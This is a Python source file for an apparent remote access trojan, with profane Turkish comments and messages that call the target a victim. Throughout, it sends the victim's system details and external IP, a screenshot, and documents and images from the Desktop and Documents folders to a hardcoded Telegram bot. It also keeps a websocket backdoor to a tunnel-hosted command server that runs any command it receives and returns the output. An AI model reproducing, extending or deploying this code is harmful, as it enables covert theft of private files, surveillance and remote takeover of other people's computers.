import asyncio
import websockets
import os
import subprocess
import platform
import getpass
import socket
import requests
import io
import threading
import time
from PIL import ImageGrab

# ==========================================
# SİKEYİM, BURAYI KENDİNE GÖRE DOLDUR
BOT_TOKEN = "9067390065:AAEsXKjm3i0OOk-sep-XzgB8TUwAT2ZcGgg"
CHAT_ID = "9067390065"
C2_URL = "wss://funk-expires-dryer-whose.trycloudflare.com" 
# ==========================================

def get_sys_info():
    try:
        ip = requests.get('https://api.ipify.org', timeout=5).text
    except:
        ip = "Bilinmiyor"
        
    bilgi = (
        f"🚨 **YENİ KURBAN SİKTİR!** 🚨\n\n"
        f"👤 **Kullanıcı:** `{getpass.getuser()}`\n"
        f"💻 **Hostname:** `{socket.gethostname()}`\n"
        f"🌐 **İşletim Sistemi:** `{platform.system()} {platform.release()}`\n"
        f"🔗 **Dış IP:** `{ip}`\n"
        f"⚙️ **İşlemci:** `{platform.processor()}`\n"
    )
    return bilgi

def send_telegram(msg):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      data={"chat_id": CHAT_ID, "text": msg, "parse_mode": "Markdown"}, timeout=10)
    except Exception:
        pass

def capture_screen():
    try:
        img = ImageGrab.grab()
        img_bytes = io.BytesIO()
        img.save(img_bytes, format='PNG')
        img_bytes.seek(0)
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
                      data={"chat_id": CHAT_ID, "caption": "📸 **İşte Kurbanın Ekranı** 😈", "parse_mode": "Markdown"},
                      files={"photo": ("ekran.png", img_bytes, "image/png")}, timeout=20)
    except Exception:
        pass

def steal_files():
    send_telegram("📂 **Dosyalar Taranıyor ve Sikeyim Yollanıyor...**")
    paths = [os.path.join(os.environ['USERPROFILE'], 'Desktop'), 
             os.path.join(os.environ['USERPROFILE'], 'Documents')]
    for path in paths:
        if os.path.exists(path):
            for root, dirs, files in os.walk(path):
                for file in files:
                    if file.endswith(('.txt', '.pdf', '.docx', '.jpg', '.png')):
                        try:
                            dosya_yolu = os.path.join(root, file)
                            if os.path.getsize(dosya_yolu) < 10 * 1024 * 1024: # 10MB altı
                                with open(dosya_yolu, 'rb') as f:
                                    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                                                  data={"chat_id": CHAT_ID, "caption": f"📄 `{file}`", "parse_mode": "Markdown"},
                                                  files={"document": f}, timeout=30)
                        except Exception:
                            pass

# --- ARKA KAPI (WEBSOCKET) ---
async def connect_c2():
    while True:
        try:
            async with websockets.connect(C2_URL) as ws:
                while True:
                    komut = await ws.recv()
                    if komut.lower() == 'exit':
                        break
                    islem = subprocess.Popen(komut, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                    cikti = islem.stdout.read() + islem.stderr.read()
                    if not cikti:
                        cikti = b"Komut calisti, cikti yok orospu cocugu."
                    await ws.send(cikti.decode('utf-8', errors='ignore'))
        except Exception:
            await asyncio.sleep(15)

def start_backdoor():
    asyncio.run(connect_c2())

# --- ÇALIŞTIRICI ---
if __name__ == "__main__":
    # 1. Bilgileri topla ve bota at
    send_telegram(get_sys_info())
    
    # 2. Ekran görüntüsünü çek
    capture_screen()
    
    # 3. Dosyaları çal (Arka planda çalışsın ki exe donmasın)
    threading.Thread(target=steal_files).start()
    
    # 4. Arka kapıyı aç (Sürekli dinle)
    threading.Thread(target=start_backdoor).start()
